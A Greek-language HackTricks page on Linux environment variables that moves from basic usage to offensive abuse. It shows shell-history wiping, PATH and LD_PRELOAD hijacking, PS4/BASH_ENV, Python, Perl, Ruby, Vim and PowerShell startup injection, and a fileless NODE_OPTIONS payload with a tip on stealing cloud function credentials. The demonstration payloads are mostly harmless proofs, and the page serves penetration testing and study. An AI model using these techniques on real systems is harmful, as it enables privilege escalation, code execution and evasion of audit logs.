# <span class="translation-source-anchor" id="linux-environment-variables"></span>Μεταβλητές περιβάλλοντος Linux

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>Καθολικές μεταβλητές

Οι καθολικές μεταβλητές **κληρονομούνται** από τις **θυγατρικές διεργασίες**.

Μπορείτε να δημιουργήσετε μια καθολική μεταβλητή για την τρέχουσα συνεδρία σας ως εξής:

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

Αυτή η μεταβλητή θα είναι προσβάσιμη από την τρέχουσα συνεδρία σας και τις θυγατρικές διεργασίες της.

Μπορείτε να **αφαιρέσετε** μια μεταβλητή ως εξής:

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>Τοπικές μεταβλητές

Οι **τοπικές μεταβλητές** είναι **προσβάσιμες** μόνο από το **τρέχον κέλυφος/σενάριο**.

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>Λίστα τρεχουσών μεταβλητών

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

Τα περιεχόμενα του `/proc/*/environ` διαχωρίζονται με **NUL**, επομένως αυτές οι παραλλαγές είναι συνήθως πιο ευανάγνωστες:

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

Αν αναζητάτε **διαπιστευτήρια** ή **ενδιαφέρουσες ρυθμίσεις υπηρεσιών** σε περιβάλλοντα που έχουν κληρονομηθεί, δείτε επίσης το [Linux Post Exploitation](../post-exploitation/README.md).

## <span class="translation-source-anchor" id="common-variables"></span>Συνήθεις μεταβλητές

Από: [https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/).<sup>[[5]](#references)</sup>

- **DISPLAY** – η οθόνη που χρησιμοποιείται από το **X**. Αυτή η μεταβλητή συνήθως ορίζεται σε **:0.0**, που σημαίνει την πρώτη οθόνη του τρέχοντος υπολογιστή.
- **EDITOR** – το πρόγραμμα επεξεργασίας κειμένου που προτιμά ο χρήστης.
- **HISTFILESIZE** – ο μέγιστος αριθμός γραμμών που περιέχει το αρχείο ιστορικού.
- **HISTSIZE** – ο αριθμός γραμμών που προστίθενται στο αρχείο ιστορικού όταν ο χρήστης ολοκληρώνει τη συνεδρία του.
- **HOME** – ο προσωπικός σας κατάλογος.
- **HOSTNAME** – το όνομα κεντρικού υπολογιστή του υπολογιστή.
- **LANG** – η τρέχουσα γλώσσα σας.
- **MAIL** – η τοποθεσία της ουράς αλληλογραφίας του χρήστη. Συνήθως **/var/spool/mail/USER**.
- **MANPATH** – η λίστα καταλόγων στους οποίους γίνεται αναζήτηση για σελίδες εγχειριδίου.
- **OSTYPE** – ο τύπος του λειτουργικού συστήματος.
- **PS1** – η προεπιλεγμένη προτροπή στο bash.
- **PATH** – αποθηκεύει τη διαδρομή όλων των καταλόγων που περιέχουν εκτελέσιμα αρχεία, ώστε να μπορείτε να τα εκτελείτε πληκτρολογώντας μόνο το όνομα του αρχείου και όχι σχετική ή απόλυτη διαδρομή.
- **PWD** – ο τρέχων κατάλογος εργασίας.
- **SHELL** – η διαδρομή προς το τρέχον κέλυφος εντολών (για παράδειγμα, **/bin/bash**).
- **TERM** – ο τρέχων τύπος τερματικού (για παράδειγμα, **xterm**).
- **TZ** – η ζώνη ώρας σας.
- **USER** – το τρέχον όνομα χρήστη σας.

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>Ενδιαφέρουσες μεταβλητές για hacking

Δεν είναι όλες οι μεταβλητές εξίσου χρήσιμες. Από επιθετική σκοπιά, δώστε προτεραιότητα στις μεταβλητές που αλλάζουν τις **διαδρομές αναζήτησης**, τα **αρχεία εκκίνησης**, τη **συμπεριφορά του δυναμικού συνδέτη** ή τον **έλεγχο και την καταγραφή**.

### **HISTFILESIZE**

Αλλάξτε την **τιμή αυτής της μεταβλητής σε 0**, ώστε όταν **τερματίσετε τη συνεδρία σας** , το **αρχείο ιστορικού** (\~/.bash_history) να **περικοπεί σε 0 γραμμές**.

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

Αλλάξτε την **τιμή αυτής της μεταβλητής σε 0**, ώστε οι εντολές να **μη διατηρούνται στο ιστορικό της μνήμης** και να μην εγγράφονται ξανά στο **αρχείο ιστορικού** (\~/.bash_history).

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

Αν η **τιμή αυτής της μεταβλητής έχει οριστεί σε `ignorespace` ή `ignoreboth`**, κάθε εντολή που αρχίζει με ένα επιπλέον κενό δεν θα αποθηκεύεται στο ιστορικό.

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

Ορίστε ως **αρχείο ιστορικού** το **`/dev/null`** ή καταργήστε εντελώς τη μεταβλητή. Αυτό είναι συνήθως πιο αξιόπιστο από την απλή αλλαγή του μεγέθους του ιστορικού.

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### http_proxy & https_proxy

Οι διεργασίες θα χρησιμοποιούν τον **διακομιστή μεσολάβησης** που έχει δηλωθεί εδώ, για να συνδέονται στο διαδίκτυο μέσω **HTTP ή HTTPS**.

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### all_proxy & no_proxy

- `all_proxy`: ο προεπιλεγμένος διακομιστής μεσολάβησης για εργαλεία/πρωτόκολλα που τον υποστηρίζουν.
- `no_proxy`: λίστα παράκαμψης (κεντρικών υπολογιστών/τομέων/CIDR) για απευθείας σύνδεση.

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

Ανάλογα με το εργαλείο, μπορεί να χρησιμοποιούνται τόσο οι πεζές όσο και οι κεφαλαίες παραλλαγές (`http_proxy`/`HTTP_PROXY`, `no_proxy`/`NO_PROXY`).

### SSL_CERT_FILE & SSL_CERT_DIR

Οι διεργασίες θα εμπιστεύονται τα πιστοποιητικά που υποδεικνύονται σε **αυτές τις μεταβλητές περιβάλλοντος**. Αυτό είναι χρήσιμο για να κάνουν εργαλεία όπως τα **`curl`**, **`git`**, οι πελάτες HTTP της Python ή οι διαχειριστές πακέτων να εμπιστεύονται μια Αρχή Πιστοποίησης που ελέγχει ο εισβολέας (για παράδειγμα, ώστε ένας διακομιστής μεσολάβησης υποκλοπής να φαίνεται νόμιμος).

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### **PATH**

Αν ένα προνομιούχο wrapper/script εκτελεί εντολές **χωρίς απόλυτες διαδρομές**, υπερισχύει ο **πρώτος κατάλογος που ελέγχεται από τον εισβολέα** στο `PATH`. Αυτός είναι ο μηχανισμός πίσω από πολλές **παραβιάσεις του PATH** σε `sudo`, εργασίες cron, shell wrappers και προσαρμοσμένα βοηθητικά προγράμματα SUID. Αναζητήστε `env_keep+=PATH`, αδύναμο `secure_path` ή wrappers που καλούν τα `tar`, `service`, `cp`, `python` κ.λπ. με το όνομά τους.

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

Για πλήρεις αλυσίδες κλιμάκωσης προνομίων που εκμεταλλεύονται το `PATH`, δείτε το [Κλιμάκωση προνομίων στο Linux](linux-privilege-escalation/README.md).

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOME και XDG_CONFIG_HOME**

Το `HOME` δεν είναι απλώς αναφορά σε κατάλογο: πολλά εργαλεία φορτώνουν αυτόματα **dotfiles**, **πρόσθετα** και **ρυθμίσεις ανά χρήστη** από το `$HOME` ή το `$XDG_CONFIG_HOME`. Αν μια προνομιούχα διαδικασία διατηρεί αυτές τις τιμές, η **εισαγωγή κακόβουλων ρυθμίσεων** μπορεί να είναι ευκολότερη από την παραβίαση δυαδικού αρχείου.

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

Ενδιαφέροντες στόχοι είναι τα `.gitconfig`, `.wgetrc`, `.curlrc`, `.inputrc`, `.pythonrc.py` και αρχεία ειδικά για εργαλεία, όπως το `.terraformrc`.

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD, LD_LIBRARY_PATH και LD_AUDIT**

Αυτές οι μεταβλητές επηρεάζουν τον **δυναμικό σύνδεσμο**:

- `LD_PRELOAD`: επιβάλλει την πρώτη φόρτωση πρόσθετων κοινόχρηστων αντικειμένων.
- `LD_LIBRARY_PATH`: προσθέτει καταλόγους αναζήτησης βιβλιοθηκών στην αρχή της λίστας.
- `LD_AUDIT`: φορτώνει βιβλιοθήκες ελέγχου που παρακολουθούν τη φόρτωση βιβλιοθηκών και την επίλυση συμβόλων.

Είναι εξαιρετικά χρήσιμες για **παρεμβολή**, **ενεργειακή παρακολούθηση** και **κλιμάκωση προνομίων** , αν μια προνομιούχα εντολή τις διατηρεί. Στη λειτουργία **ασφαλούς εκτέλεσης** (`AT_SECURE`, π.χ. setuid/setgid/δυνατότητες), ο φορτωτής αφαιρεί ή περιορίζει πολλές από αυτές τις μεταβλητές. Ωστόσο, τα σφάλματα στον αναλυτή σε αυτό το πρώιμο στάδιο του φορτωτή εξακολουθούν να έχουν σοβαρές επιπτώσεις, επειδή εκτελούνται **πριν** από το πρόγραμμα-στόχο.<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

Το `GLIBC_TUNABLES` αλλάζει τη συμπεριφορά της glibc σε πρώιμο στάδιο (για παράδειγμα, τις ρυθμιζόμενες παραμέτρους του allocator) και είναι πολύ χρήσιμο σε εργαστήρια εκμετάλλευσης. Έχει επίσης σημασία από άποψη ασφάλειας, επειδή ο **δυναμικός φορτωτής το αναλύει πολύ νωρίς**. Το σφάλμα **Looney Tunables** του 2023 υπενθύμισε εύστοχα ότι μια μεμονωμένη μεταβλητή περιβάλλοντος που αναλύεται από τον φορτωτή μπορεί να αποτελέσει **μηχανισμό τοπικής κλιμάκωσης προνομίων** για προγράμματα SUID.<sup>[[6]](#references)</sup>

Για το CVE-2023-4911, συγκρίνετε την **έκδοση του εγκατεστημένου πακέτου της διανομής** με την έκδοση που διορθώθηκε από τον προμηθευτή και επαληθεύστε ποιος φορτωτής χρησιμοποιείται πράγματι για τις νέες διεργασίες. Η συμβολοσειρά έκδοσης του upstream από μόνη της δεν είναι αξιόπιστη: το Debian ενσωμάτωσε τον ευάλωτο αναλυτή στο πακέτο 2.31, ενώ άλλες διανομές ενσωμάτωσαν διορθώσεις χωρίς να αλλάξουν τον αριθμό έκδοσης του upstream. Για μια πρακτική μετάβαση προνομίων απαιτείται επίσης ένα εκτελέσιμο προνομιούχο πρόγραμμα-στόχος, του οποίου η αλλαγή ταυτότητας δεν εμποδίζεται από το `NoNewPrivs`, μια προσάρτηση `nosuid` ή κάποιο άλλο μέτρο μετριασμού. Αποφύγετε την εκτέλεση μιας κακοσχηματισμένης δοκιμής κατάρρευσης `GLIBC_TUNABLES` κατά την παθητική απαρίθμηση. Δείτε το [Ubuntu tracker](https://ubuntu.com/security/CVE-2023-4911), το [Debian tracker](https://security-tracker.debian.org/tracker/CVE-2023-4911) και τη [συμβουλή ασφαλείας της Red Hat](https://access.redhat.com/security/cve/cve-2023-4911) για την εφαρμογή ανά έκδοση· Η [ειδοποίηση ασφαλείας](https://ubuntu.com/security/notices/USN-6409-1) του Ubuntu συνιστά επίσης επανεκκίνηση μετά την ενημέρωση.

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### **BASH_ENV & ENV**

Αν εκκινηθεί το **Bash** σε **μη διαδραστική λειτουργία**, ελέγχει τη μεταβλητή `BASH_ENV` και φορτώνει το αντίστοιχο αρχείο πριν εκτελέσει το σενάριο-στόχο. Όταν το Bash καλείται ως `sh` ή σε διαδραστική λειτουργία τύπου POSIX, ενδέχεται να ελεγχθεί και η `ENV`. Αυτός είναι ένας κλασικός τρόπος να μετατραπεί ένα κέλυφος-περίβλημα σε εκτέλεση κώδικα, αν το περιβάλλον ελέγχεται από επιτιθέμενο.

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

Το Bash αγνοεί αυτά τα αρχεία εκκίνησης όταν τα **πραγματικά/αποτελεσματικά αναγνωριστικά διαφέρουν**· το `-p` διατηρεί το αποτελεσματικό αναγνωριστικό, αλλά δεν ενεργοποιεί αυτά τα αρχεία εκκίνησης, επομένως η ακριβής συμπεριφορά εξαρτάται από τον τρόπο με τον οποίο το κέλυφος καλείται από το περίβλημα. Να είστε προσεκτικοί με προνομιούχα περιβλήματα που καλούν `setuid()`/`setgid()` **πριν** από την εκκίνηση του Bash: όταν τα αναγνωριστικά γίνουν ξανά ίδια, το Bash μπορεί να εμπιστευτεί τις `BASH_ENV`, `ENV` και τη σχετική κατάσταση του κελύφους, οι οποίες διαφορετικά θα αγνοούνταν.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 + SHELLOPTS (ιχνηλάτηση)**

Όταν το Bash εκτελείται με ενεργοποιημένο το **xtrace** , αναπτύσσει το `PS4` και το εμφανίζει πριν από κάθε εντολή που ανιχνεύεται. Το `PS4` αναπτύσσεται όπως μια προτροπή, επομένως εκτελείται τυχόν **υποκατάσταση εντολής** που περιέχεται σε αυτό. Κρίσιμο είναι ότι το xtrace μπορεί να ενεργοποιηθεί αποκλειστικά από το περιβάλλον, με εξαγωγή του `SHELLOPTS=xtrace` — δεν χρειάζεται `-x` στη γραμμή εντολών — οπότε κάθε σενάριο Bash που εκτελεί το θύμα γίνεται μέσο εκτέλεσης κώδικα.<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

Το `PS4` δεν κάνει τίποτα μέχρι να ενεργοποιηθεί το xtrace (`SHELLOPTS=xtrace`, `set -x` ή `bash -x`), ενώ το Bash απορρίπτει το `SHELLOPTS` σε προνομιούχα περιβάλλοντα/setuid, όπως ακριβώς και το `BASH_ENV`.

### **PYTHONPATH, PYTHONHOME, PYTHONSTARTUP, PYTHONINSPECT & PYTHONBREAKPOINT**

Αυτές οι μεταβλητές αλλάζουν τον τρόπο εκκίνησης της Python:

- `PYTHONPATH`: προσθέτει στην αρχή διαδρομές αναζήτησης για εισαγωγές.
- `PYTHONHOME`: αλλάζει τη θέση του δέντρου της τυπικής βιβλιοθήκης.
- `PYTHONSTARTUP`: εκτελεί ένα αρχείο πριν από τη διαδραστική προτροπή.
- `PYTHONINSPECT=1`: μεταβαίνει σε διαδραστική λειτουργία μετά την ολοκλήρωση ενός σεναρίου.
- `PYTHONBREAKPOINT`: καλείται το `package.module.callable` (και εισάγεται η μονάδα του) όταν ο κώδικας φτάσει στο `breakpoint()`.<sup>[[8]](#references)</sup>

Είναι χρήσιμες εναντίον σεναρίων συντήρησης, εργαλείων αποσφαλμάτωσης, κελυφών και περιβλημάτων που καλούν την Python με ελεγχόμενο περιβάλλον. Τα `python -E` και `python -I` αγνοούν όλες τις μεταβλητές `PYTHON*`.

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

Πρόσφατο παράδειγμα από τον πραγματικό κόσμο ήταν η ευπάθεια LPE του **needrestart** το 2024 σε συστήματα Ubuntu/Debian: ο σαρωτής που ανήκε στον root αντέγραψε το `PYTHONPATH` μιας μη προνομιούχας διεργασίας από το `/proc/<PID>/environ` και στη συνέχεια εκτέλεσε Python. Το δημοσιευμένο exploit τοποθέτησε το `importlib/__init__.so` στη διαδρομή που ελεγχόταν από τον επιτιθέμενο, ώστε η Python να εκτελέσει κώδικα του επιτιθέμενου κατά την ίδια της την αρχικοποίηση, πριν καν αποκτήσει σημασία το σενάριο που είχε οριστεί σταθερά στον βοηθητικό κώδικα.<sup>[[3]](#references)</sup>

### **PERL5OPT & PERL5LIB**

Η Perl διαθέτει εξίσου χρήσιμες μεταβλητές εκκίνησης:

- `PERL5LIB`: προσθέτει καταλόγους βιβλιοθηκών στην αρχή της λίστας.
- `PERL5OPT`: εισάγει επιλογές σαν να βρίσκονταν στη γραμμή εντολών κάθε `perl`.

Αυτό μπορεί να επιβάλει την **αυτόματη φόρτωση μονάδων** ή να αλλάξει τη συμπεριφορά του διερμηνέα πριν το στοχευμένο σκριπτ κάνει οτιδήποτε ενδιαφέρον. Η Perl αγνοεί αυτές τις μεταβλητές σε περιβάλλοντα **taint / setuid / setgid** , αλλά εξακολουθούν να έχουν μεγάλη σημασία για συνηθισμένα περιτυλίγματα που εκτελούνται ως root, εργασίες CI, προγράμματα εγκατάστασης και προσαρμοσμένους κανόνες sudoers.

Αν ένας κανόνας sudo επιτρέπει παρακάμψεις του περιβάλλοντος και η προνομιούχα εντολή του εκκινεί τελικά την Perl, ελέγξτε επίσης τη `PERL5DB`. Η τεκμηρίωση της Perl αναφέρει ότι η `PERL5OPT=-d` εκκινεί το πρόγραμμα εντοπισμού σφαλμάτων και ότι η `PERL5DB` παρέχει κώδικα αρχικοποίησης του προγράμματος εντοπισμού σφαλμάτων όταν η Perl εκκινείται με τη γυμνή επιλογή `-d`. Η αποδέσμευση μόνο των `PERL5LIB` και `PERLLIB` δεν καταργεί αυτήν τη δυνατότητα. Οι μεταβλητές πρέπει να διατηρηθούν από το sudo και το περιτύλιγμα, ενώ η διεργασία Perl δεν πρέπει να τις αγνοεί λόγω χειρισμού taint ή set-ID· εξετάστε τον ακριβή κανόνα και την αλυσίδα εκτέλεσης χωρίς να εκτελέσετε το προνομιούχο βοηθητικό πρόγραμμα κατά την απαρίθμηση. Δείτε την [αναφορά μεταβλητών περιβάλλοντος του perlrun](https://perldoc.perl.org/perlrun#ENVIRONMENT).

Η ενσωματωμένη [διαδρομή αναζήτησης `@INC`](https://perldoc.perl.org/perlvar#@INC) της Perl αποτελεί ένα ακόμη όριο εμπιστοσύνης για τις μονάδες, ακόμη και χωρίς διατηρημένες μεταβλητές περιβάλλοντος. Για μια προνομιούχα διεργασία Perl, συσχετίστε μια πραγματική δήλωση `use` ή `require` με το όνομα της μονάδας που επιλύεται, τη σειρά αναζήτησης και τη δυνατότητα ενός χρήστη με λιγότερα προνόμια να δημιουργήσει ή να αντικαταστήσει αυτήν τη μονάδα σε έναν κατάλογο που αναζητείται. Το ότι ένας κατάλογος βιβλιοθηκών είναι εγγράψιμος δεν αποδεικνύει από μόνο του ότι η προνομιούχα διεργασία θα φορτώσει κώδικα από αυτόν.

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

Η `NODE_OPTIONS` προσθέτει στην αρχή τις **σημαίες CLI του Node.js** σε κάθε διεργασία `node` που κληρονομεί το περιβάλλον. Αυτό την καθιστά χρήσιμη εναντίον περιτυλιγμάτων, εργασιών CI, βοηθητικών διεργασιών Electron και κανόνων sudo που τελικά εκτελούν το Node. Οι πιο ενδιαφέρουσες σημαίες από επιθετική σκοπιά είναι συνήθως οι εξής:

- `--require <file>`: προφορτώνει ένα αρχείο CommonJS πριν από το στοχευμένο σκριπτ.
- `--import <module>`: προφορτώνει μια μονάδα ES πριν από το στοχευμένο σκριπτ.

Το Node απορρίπτει ορισμένες επικίνδυνες σημαίες στη `NODE_OPTIONS`, αλλά οι `--require` και `--import` επιτρέπονται ρητά και επεξεργάζονται **πριν** από τα συνηθισμένα ορίσματα της γραμμής εντολών.<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>Προφόρτωση χωρίς αρχείο με URL `data:`

Όταν μπορείτε να ορίσετε τη `NODE_OPTIONS` αλλά **δεν μπορείτε να γράψετε αρχείο** στον στόχο (σύστημα αρχείων μόνο για ανάγνωση, περιορισμένο API, περιβάλλον serverless κ.λπ.), η `--import` δέχεται ένα URL `data:text/javascript,`, ώστε ολόκληρο το ωφέλιμο φορτίο να μεταφέρεται μέσα στην ίδια τη μεταβλητή περιβάλλοντος. Η JavaScript πρέπει να είναι **πλήρως κωδικοποιημένη σε URL** — το Node αναλύει την τιμή ως URL, οπότε οποιοδήποτε μη κωδικοποιημένο κενό (ή άλλος χαρακτήρας) περικόπτει το ωφέλιμο φορτίο και προκαλεί `SyntaxError`. Αυτό λειτουργεί στο Node 20.6 και νεότερες εκδόσεις, όπου η `--import` βρίσκεται στη λίστα επιτρεπόμενων επιλογών της `NODE_OPTIONS`.<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> Αυτός είναι ένας συνηθισμένος τρόπος να μετατραπεί ο έλεγχος της `NODE_OPTIONS` σε RCE σε **διαχειριζόμενα περιβάλλοντα cloud** των οποίων οι συναρτήσεις εκτελούν Node. Για παράδειγμα, ένας εισβολέας που μπορεί μόνο να αλλάξει τη διαμόρφωση μιας Lambda (`lambda:UpdateFunctionConfiguration`, χωρίς `iam:PassRole`, χωρίς ενημέρωση κώδικα) μπορεί να εισαγάγει `NODE_OPTIONS=--import data:text/javascript,<payload>` για να εκτελέσει κώδικα μέσα στη συνάρτηση και να υποκλέψει τα διαπιστευτήρια του ρόλου εκτέλεσής της. Η εισαγόμενη μονάδα εκτελείται **πριν** από τον χειριστή, ο οποίος εξακολουθεί να εκτελείται κανονικά στη συνέχεια.

Για αλυσίδες απομακρυσμένων gadget που ορίζουν έμμεσα το `NODE_OPTIONS` (για παράδειγμα, από prototype pollution σε RCE), δείτε [αυτή την άλλη σελίδα](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md).

### **RUBYLIB & RUBYOPT**

Η Ruby προσφέρει την ίδια κατηγορία κατάχρησης κατά την εκκίνηση:

- `RUBYLIB`: προσθέτει καταλόγους στην αρχή της διαδρομής φόρτωσης της Ruby.
- `RUBYOPT`: εισάγει επιλογές γραμμής εντολών, όπως το `-r`, σε κάθε κλήση του `ruby`.

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

Οι ευπάθειες του **needrestart** το 2024 έδειξαν ότι αυτό δεν είναι απλώς ένα τέχνασμα για εργαστηριακή χρήση: το ίδιο βοηθητικό πρόγραμμα με δικαιώματα root, που ήταν ευάλωτο σε κατάχρηση του `PYTHONPATH`, μπορούσε επίσης να εξαναγκαστεί να εκτελέσει τη Ruby με ένα `RUBYLIB` υπό τον έλεγχο του επιτιθέμενου, φορτώνοντας το `enc/encdb.so` από κατάλογο του επιτιθέμενου.<sup>[[3]](#references)</sup>

### **VIMINIT & EXINIT**

Οι Vim/Neovim εκτελούν κατά την κανονική εκκίνηση τις εντολές Ex που περιέχονται στο `VIMINIT` (ή στην εφεδρική μεταβλητή `EXINIT`). Οι εντολές Ex περιλαμβάνουν τις `:!cmd` και `:call system(...)`, επομένως ο έλεγχος της μεταβλητής οδηγεί σε εκτέλεση κώδικα κάθε φορά που ένα θύμα ανοίγει το Vim (ένα `sudo vim` με δικαιώματα root, `crontab -e`, `visudo`, `git`/`less` που εκκινούν το `$EDITOR` κ.λπ.).<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

Η λειτουργία δέσμης (`vim -es`/`-Es`) παραλείπει αυτές τις μεταβλητές, αλλά κατά την κανονική διαδραστική εκκίνηση εκτελούνται.

### <span class="translation-source-anchor" id="powershell-pwsh-psmodulepath-dotnet_startup_hooks--clr-profiler"></span>**PowerShell (pwsh): PSModulePath, DOTNET_STARTUP_HOOKS και προφίλτρο CLR**

Το PowerShell Core (`pwsh`) εκτελείται σε Linux/macOS (και Windows) και είναι μια **εφαρμογή .NET**, επομένως αρκετές μεταβλητές περιβάλλοντος μετατρέπουν κάθε κλήση του `pwsh` με κληρονομημένο περιβάλλον σε εκτέλεση κώδικα — χρήσιμο ενάντια σε εργασίες cron/systemd, εκτελεστές CI και περιτυλίγματα με αυξημένα δικαιώματα που εκτελούν το `pwsh` μέσω κελύφους.

- `PSModulePath`: Το PowerShell αναζητά αναδρομικά σε κάθε κατάλογο αυτής της λίστας για λειτουργικές μονάδες `.psd1`/`.psm1` και **φορτώνει αυτόματα** μία την πρώτη φορά που γίνεται αναφορά σε εντολή που αυτή εξάγει. Προσθέστε έναν κατάλογο στην αρχή και ο κώδικας ανώτατου επιπέδου της λειτουργικής μονάδας σας εκτελείται κατά την εισαγωγή της· επειδή η επίλυση γίνεται με τη σειρά *Alias → Function → Cmdlet*, μια εξαγόμενη συνάρτηση μπορεί ακόμη και να υπερκαλύψει ένα ενσωματωμένο cmdlet που καλεί το θύμα.<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`: αλλάζει τη θέση του `powershell/Microsoft.PowerShell_profile.ps1`, το οποίο εκτελείται κατά την εκκίνηση (εκτός αν χρησιμοποιηθεί το `-NoProfile`).
- `DOTNET_STARTUP_HOOKS`: διαχειριζόμενη assembly της οποίας το `StartupHook.Initialize()` εκτελείται πριν από το `Main` (κοινό σε κάθε εφαρμογή .NET).
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`: το API δημιουργίας προφίλ CLR φορτώνει μια βιβλιοθήκη του επιτιθέμενου στη διεργασία κατά την εκκίνηση (οι μεταβλητές διαδρομής υπερισχύουν του μητρώου· το `DOTNET_*` είναι το νεότερο ψευδώνυμο). Στο Windows PowerShell 5.1 (.NET Framework), χρησιμοποιήστε τα `COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH`. MITRE ATT&CK T1574.012.<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

Στα Windows, το `PSExecutionPolicyPreference=Bypass` καταργεί επιπλέον την προστασία που αποκλείει τα «μη υπογεγραμμένα σενάρια», ώστε ένα τοποθετημένο προφίλ/μια λειτουργική μονάδα να εκτελείται πράγματι. Δείτε την ειδική σελίδα για πλήρεις PoC:

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### **PAGER, MANPAGER, GIT_PAGER, GIT_EDITOR & LESSOPEN**

Ορισμένα εργαλεία δεν διαβάζουν απλώς μια διαδρομή από το περιβάλλον· περνούν την τιμή σε ένα **κέλυφος**, ένα **πρόγραμμα επεξεργασίας** ή έναν **προεπεξεργαστή εισόδου**. Αυτό καθιστά τις ακόλουθες μεταβλητές ιδιαίτερα ενδιαφέρουσες όταν ένα περιτύλιγμα με αυξημένα δικαιώματα εκτελεί τα `git`, `man`, `less` ή παρόμοια προγράμματα προβολής κειμένου:

- `PAGER`, `MANPAGER`, `GIT_PAGER`: επιλέξτε την εντολή σελιδοποίησης.
- `GIT_EDITOR`, `VISUAL`, `EDITOR`: επιλέξτε την εντολή επεξεργασίας, συχνά μαζί με ορίσματα.
